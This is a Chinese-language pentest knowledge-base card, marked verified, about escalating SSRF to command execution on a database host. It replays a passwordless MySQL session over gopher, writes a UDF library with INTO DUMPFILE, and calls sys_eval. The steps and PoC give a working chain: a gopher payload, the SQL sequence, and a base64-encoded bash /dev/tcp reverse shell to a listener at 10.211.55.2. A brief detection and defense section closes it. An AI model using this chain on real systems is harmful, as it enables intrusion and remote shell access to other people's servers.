---
id: web-generic-ssrf-gopher-mysql-replay-udf-rce
title: SSRF 经 gopher 重放 MySQL 空口令会话，写 UDF 插件提权并反弹 shell
type: scenario
domain: web
path: web/generic/ssrf
technique: ssrf-gopher-mysql-replay-udf-command-exec
tags:
- ssrf
- gopher
- mysql
- udf
- dumpfile
- privilege-escalation
- reverse-shell
- protocol-replay
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V913
  verified_at: '2026-11-17T16:51:16+08:00'
  notes: 已对照9053原文与关键图核对：img53 mysql -uroot 空口令(5.6.51)、img54/56 tcpdump 抓包转 gopher(载荷 %a1%00%00%01%85%a2%3f%00 开头与卡内 PoC 一致)并回显 union 查询、img57/58 show variables like '%plugin%' 得 plugin_dir=/usr/lib/mysql/plugin/、img59/60 DUMPFILE 写入 udf.so(ls -l 可见 mysql:mysql)、img61 反弹 shell base64 字符串与卡内逐字一致。链路为空口令会话抓包→gopher 重放→写 UDF→CREATE FUNCTION sys_eval→base64 反弹 shell，完整可打通。dedup：与 web-generic-ssrf-curl-gopher-mysql-tcpdump-replay（仅重放读数据，变体只提 outfile 写马）、pentest-privilege-escalation-mysql-udf-dumpfile-root（已有 DB 会话的 UDF）均为不同环节，本卡是二者组合的无直连会话完整链，--force 保留成立；dup-scan 无 pair。cve 空，原文未给版本。未复现。
url: /docs/web/generic/ssrf/web-generic-ssrf-gopher-mysql-replay-udf-rce/
draft: false
kb_aliases:
- SSRF 打 MySQL UDF
- gopher 重放 MySQL 写 udf.so
- MySQL 插件目录 UDF
- sys_eval 反弹 shell
- tcpdump 抓 MySQL 会话
---

## 一句话结论

内网 MySQL 空口令且只能经 SSRF 访问时，用 tcpdump 抓取一次真实客户端会话的原始字节（认证响应 + COM_QUERY），URL 编码后经 gopher 重放即可执行任意 SQL；把查询换成 `SELECT 0x... INTO DUMPFILE '<plugin_dir>/udf.so'`、`CREATE FUNCTION sys_eval ...`，再调用 `sys_eval` 执行 base64 编码的反弹 shell，即可从 SSRF 升级为数据库主机命令执行。

## 原理

- gopher 可原样发送 TCP 字节流，MySQL 协议由「长度+序号+payload」的二进制包组成，重放完整客户端→服务端会话即可完成认证与查询。
- 空口令账号的认证响应长度为 0，不依赖服务端 greeting 的随机 salt，因此抓到的认证包可跨连接重放；非空口令的 `mysql_native_password` 响应依赖 salt，直接重放会失败。
- 需要再执行新 SQL（写 UDF、建函数、调用函数）时，可以重复「抓包→重放」流程，或把多条 COM_QUERY 拼进同一字节流一次发送；`show variables like '%plugin%'` 可读取 `plugin_dir`。
- UDF 提权：`FILE` 权限 + `secure_file_priv` 为空时，`SELECT 0x<so hex> INTO DUMPFILE '<plugin_dir>/udf.so'` 写入共享库；`CREATE FUNCTION sys_eval RETURNS STRING SONAME 'udf.so'` 让 mysqld 加载并注册函数；`SELECT sys_eval('...')` 以 mysqld 运行用户执行系统命令（通常为 mysql，非 root）。
- 反弹 shell 命令先 base64 编码再拼接 `echo <b64>|base64 -d|bash -i`，可避免引号/特殊字符在多重编码与 SQL 字符串中被破坏。

## 触发条件

- SSRF 入口支持 gopher 且可回显或可观察副作用；
- 内网 MySQL 可达，账号空口令或已知口令且能构造认证包；
- 账号具备 `FILE` 权限，`secure_file_priv` 为空或允许写 `plugin_dir`，`plugin_dir` 对 mysqld 可写；
- mysqld 未被 AppArmor/SELinux 限制加载共享库与执行命令。

## 利用步骤

1. dict/gopher 探测 3306 可达性，确认空口令（如 `mysql -h <ip> -uroot` 直连）。
2. 在可控环境用 tcpdump 抓取客户端→服务端会话：`tcpdump -i lo port 3306 -w mysql.pcapng`，执行 `select @@version_comment limit 1` 等。
3. Wireshark「追踪 TCP 流」导出客户端方向原始数据，转成 `%xx` 形式的 gopher URL，经 SSRF 重放验证回显。
4. 抓取 `show variables like '%plugin%';` 的会话并重放，得到 `plugin_dir`。
5. 准备与目标架构匹配的 UDF `.so`，转十六进制，抓取/构造 `SELECT 0x... INTO DUMPFILE '<plugin_dir>/udf.so';` 的会话并重放。
6. 重放 `CREATE FUNCTION sys_eval RETURNS STRING SONAME 'udf.so';`，再重放 `select sys_eval('echo <base64>|base64 -d|bash -i');`。
7. 监听反弹端口，确认 shell 来源为数据库主机。

## PoC

```text
# 生成的 gopher 载荷（示意）
gopher://172.72.23.29:3306/_%a1%00%00%01%85%a2%3f%00...%01

# 关键 SQL 序列
select @@version_comment limit 1;
show variables like '%plugin%';           # plugin_dir=/usr/lib/mysql/plugin/
SELECT 0x7f454c460... INTO DUMPFILE '/usr/lib/mysql/plugin/udf.so';
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'udf.so';
select sys_eval('echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4yMTEuNTUuMi8yMzMzIDA+JjE=|base64 -d|bash -i');
```

## 变体与关联

- 非空口令：用协议感知工具按目标 salt 现算认证包，或在同实例抓包；空口令是重放可行的关键。
- 只读数据时无需 UDF：重放 `select ...` 即可读表/账号。
- 与「gopher+tcpdump 重放 MySQL 读取数据」卡共享采集与编码方法；与「MySQL UDF DUMPFILE 提权」卡共享 UDF 原理，本卡侧重 SSRF 无直连会话的投递链。

## 检测与防御

- 检测：SSRF 主机向 3306 发起异常连接；MySQL 日志出现 `INTO DUMPFILE`、`CREATE FUNCTION ... SONAME`、`sys_eval` 等语句；plugin 目录出现新 `.so`；mysqld 子进程出现 shell 反弹。
- 防御：MySQL 禁止空口令与弱口令，最小化 FILE 权限；`secure_file_priv` 指向专用目录；`plugin_dir` 仅 root 可写；禁用 UDF 或限制 `CREATE FUNCTION`；SSRF 出口禁 gopher 并隔离数据库网段。
